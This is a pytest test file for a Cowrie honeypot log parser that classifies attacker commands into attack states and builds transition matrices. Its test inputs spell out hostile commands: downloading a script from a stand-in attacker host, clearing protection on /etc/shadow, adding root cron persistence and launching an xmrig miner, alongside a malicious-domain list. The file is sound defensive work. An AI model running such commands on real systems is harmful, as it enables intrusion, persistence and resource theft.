"""
Unit tests for Q-Cowrie Log Parser & Transition Probability Computation.
"""

import os
import json
import pytest
import numpy as np

from q_cowrie.constants import (
    AttackState,
    AttackAction,
    NUM_STATES,
    NUM_ACTIONS,
)
from q_cowrie.log_parser import CowrieLogParser


@pytest.fixture
def parser(tmp_path):
    # Create temporary malicious domains file
    mal_file = tmp_path / "malicious.txt"
    mal_file.write_text("evil-miner.org\npool.minexmr.com\nxmrig\n", encoding="utf-8")
    return CowrieLogParser(malicious_domains_file=str(mal_file))


def test_command_classification(parser):
    # Reconnaissance (A1 -> S0)
    s, a = parser.classify_command("uname -a")
    assert s == AttackState.S0_RECONNAISSANCE
    assert a == AttackAction.A1_SYSTEM_RECON

    s, a = parser.classify_command("cat /proc/cpuinfo | grep 'model name'")
    assert s == AttackState.S0_RECONNAISSANCE
    assert a == AttackAction.A1_SYSTEM_RECON

    # SSH Config (A2 -> S1)
    s, a = parser.classify_command("cat ~/.ssh/authorized_keys")
    assert s == AttackState.S1_INITIAL_COMPROMISE
    assert a == AttackAction.A2_SSH_CONFIG

    # Remote Scripts (A4 -> S6)
    s, a = parser.classify_command("curl -O http://evil-miner.org/script.sh")
    assert s == AttackState.S6_COMMAND_AND_CONTROL
    assert a == AttackAction.A4_EXECUTE_REMOTE_SCRIPTS

    # Disable Security (A5 -> S4)
    s, a = parser.classify_command("chattr -ia /etc/shadow")
    assert s == AttackState.S4_DEFENCE_EVASION
    assert a == AttackAction.A5_DISABLE_SECURITY

    # Resource Manipulation (A6 -> S5)
    s, a = parser.classify_command("./xmrig -o pool.minexmr.com:443")
    assert s == AttackState.S5_RESOURCE_HIJACKING
    assert a == AttackAction.A6_RESOURCE_MANIPULATION

    # Persistence (A3 -> S7)
    s, a = parser.classify_command("echo '@reboot /tmp/p' >> /var/spool/cron/crontabs/root")
    assert s == AttackState.S7_PERSISTENCE
    assert a == AttackAction.A3_MODIFY_SYSTEM_FILES


def test_malicious_detection(parser):
    assert parser.is_malicious_url_or_payload("curl http://evil-miner.org/setup.sh") is True
    assert parser.is_malicious_url_or_payload("wget http://debian.org/packages.gz") is False


def test_parse_log_file(parser, tmp_path):
    log_file = tmp_path / "test_cowrie.json"
    log_content = (
        '{"timestamp": "2024-02-12T12:00:00Z", "eventid": "cowrie.command.input", "input": "uname -a", "session": "s1", "src_ip": "1.2.3.4", "dst_port": 22}\n'
        '{"timestamp": "2024-02-12T12:00:05Z", "eventid": "cowrie.command.input", "input": "curl -O http://evil-miner.org/sh", "session": "s1", "src_ip": "1.2.3.4", "dst_port": 22}\n'
    )
    log_file.write_text(log_content, encoding="utf-8")

    records = parser.parse_log_file(str(log_file))
    assert len(records) == 2
    assert records[0]["state"] == int(AttackState.S0_RECONNAISSANCE)
    assert records[1]["state"] == int(AttackState.S6_COMMAND_AND_CONTROL)


def test_transition_matrix_computation(parser, tmp_path):
    log_file = tmp_path / "test_cowrie.json"
    log_content = (
        '{"timestamp": "2024-02-12T12:00:00Z", "eventid": "cowrie.command.input", "input": "uname -a", "session": "s1"}\n'
        '{"timestamp": "2024-02-12T12:00:05Z", "eventid": "cowrie.command.input", "input": "chmod +x /tmp/test.sh", "session": "s1"}\n'
        '{"timestamp": "2024-02-12T12:00:10Z", "eventid": "cowrie.command.input", "input": "echo \'* * * * *\' >> /etc/crontab", "session": "s1"}\n'
    )
    log_file.write_text(log_content, encoding="utf-8")
    records = parser.parse_log_file(str(log_file))

    matrix = parser.compute_transition_probabilities(records)
    assert matrix.shape == (NUM_STATES, NUM_ACTIONS, NUM_STATES)

    # Each row (s, a) must sum to 1.0 (valid probability distribution)
    for s in range(NUM_STATES):
        for a in range(NUM_ACTIONS):
            prob_sum = np.sum(matrix[s, a, :])
            assert np.isclose(prob_sum, 1.0, atol=1e-5), f"Sum for state {s}, action {a} is {prob_sum}"


def test_matrix_save_and_load(parser, tmp_path):
    matrix = np.random.dirichlet(np.ones(NUM_STATES), size=(NUM_STATES, NUM_ACTIONS))
    matrix_file = tmp_path / "matrix.json"

    parser.save_transition_matrix(matrix, str(matrix_file))
    assert os.path.exists(str(matrix_file))

    loaded = parser.load_transition_matrix(str(matrix_file))
    assert loaded.shape == matrix.shape
    assert np.allclose(matrix, loaded)
